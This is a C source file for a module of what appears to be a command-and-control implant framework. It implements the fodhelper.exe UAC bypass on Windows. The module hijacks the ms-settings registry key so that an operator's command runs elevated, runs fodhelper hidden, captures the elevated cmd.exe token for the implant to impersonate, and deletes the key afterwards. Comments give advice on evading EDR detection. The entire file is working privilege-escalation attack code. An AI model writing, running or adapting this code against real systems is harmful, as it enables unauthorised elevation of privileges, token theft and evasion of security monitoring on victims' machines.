#include "../../module_interface.h"
#include "../shared/elev_helpers.c"
#include <shellapi.h>
#include <shlobj.h>

// NOTE: fodhelper.exe is widely signatured by EDR/AV. Prefer wsreset,
// computerdefaults, slui, or diskcleanup bypasses for real engagements.
// Kept for completeness and targets without EDR.

static MODULE_INFO g_info = {
    .version     = MODULE_VERSION,
    .name        = "uac_fodhelper",
    .description = "UAC bypass via fodhelper.exe [DETECTED by most EDR] — use wsreset/computerdefaults instead"
};

MODULE_API MODULE_INFO* WINAPI PRISM_GETINFO(void) { return &g_info; }
MODULE_API void WINAPI PRISM_CLEANUP(PBYTE output) { if (output) HeapFree(GetProcessHeap(), 0, output); }

// Fodhelper.exe auto-elevates and reads HKCU\Software\Classes\ms-settings\Shell\Open\command
// We hijack that key to launch our payload as high-integrity.
//
// args (optional): command to run elevated. If empty, a silent default
// payload is used that proves elevation (whoami/groups to a file) and
// idles long enough for the bypass module to grab the elevated token
// for the implant to impersonate.
MODULE_API DWORD WINAPI PRISM_ENTRY(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len) {
    const char* reg_path = "Software\\Classes\\ms-settings\\Shell\\Open\\command";
    HKEY hKey;

    // Use the operator's command, or fall back to a silent default that
    // writes the integrity proof and idles so we can capture its token.
    char cmd_buf[1024];
    DWORD cmd_len;
    if (args && args_len > 0) {
        cmd_len = min(args_len, sizeof(cmd_buf) - 1);
        memcpy(cmd_buf, args, cmd_len);
        cmd_buf[cmd_len] = '\0';
    } else {
        // Silent default — no console window, no Settings popup chase.
        // Keep cmd alive for ~25s after writing the proof so the implant
        // can find and capture the elevated child token. `ping -n` is the
        // standard UACME trick — works on every Windows version, no
        // external deps, exits cleanly when the count is done.
        _snprintf(cmd_buf, sizeof(cmd_buf),
            "cmd.exe /c \"whoami /groups > \"" ELEV_PROOF_PATH "\" & ping -n 25 127.0.0.1 >nul\"");
        cmd_len = (DWORD)strlen(cmd_buf);
    }

    LONG result = RegCreateKeyExA(HKEY_CURRENT_USER, reg_path, 0, NULL,
                             REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &hKey, NULL);
    if (result != ERROR_SUCCESS) {
        const char* err = "RegCreateKey failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    RegSetValueExA(hKey, NULL, 0, REG_SZ, (BYTE*)cmd_buf, cmd_len + 1);
    RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ, (BYTE*)"", 1);
    RegCloseKey(hKey);

    SHELLEXECUTEINFOA sei = { 0 };
    sei.cbSize = sizeof(sei);
    sei.lpFile = "C:\\Windows\\System32\\fodhelper.exe";
    sei.nShow  = SW_HIDE;
    sei.fMask  = SEE_MASK_NOCLOSEPROCESS;

    if (!ShellExecuteExA(&sei) || (UINT_PTR)sei.hInstApp <= 32) {
        RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\Classes\\ms-settings");
        const char* err = "ShellExecuteEx fodhelper failed";
        *output_len = (DWORD)strlen(err);
        *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
        memcpy(*output, err, *output_len);
        return MOD_ERROR;
    }

    // The default payload idles for 25s after writing the proof so we
    // have time to find a high-integrity cmd.exe and stage its PID. If
    // the operator passed a custom command, don't wait — they want a
    // one-shot and may not want a long-running child.
    if (args && args_len > 0) {
        WaitForSingleObject(sei.hProcess, 5000);
    } else {
        // Poll for the elevated child as soon as fodhelper spawns it.
        elev_wait_and_capture_token("cmd.exe", 20000);
        // Give the child time to finish its work before cleanup.
        WaitForSingleObject(sei.hProcess, 30000);
    }
    CloseHandle(sei.hProcess);

    RegDeleteTreeA(HKEY_CURRENT_USER, "Software\\Classes\\ms-settings");

    const char* ok = "elevated via fodhelper";
    *output_len = (DWORD)strlen(ok);
    *output = (PBYTE)HeapAlloc(GetProcessHeap(), 0, *output_len);
    memcpy(*output, ok, *output_len);
    return MOD_SUCCESS;
}
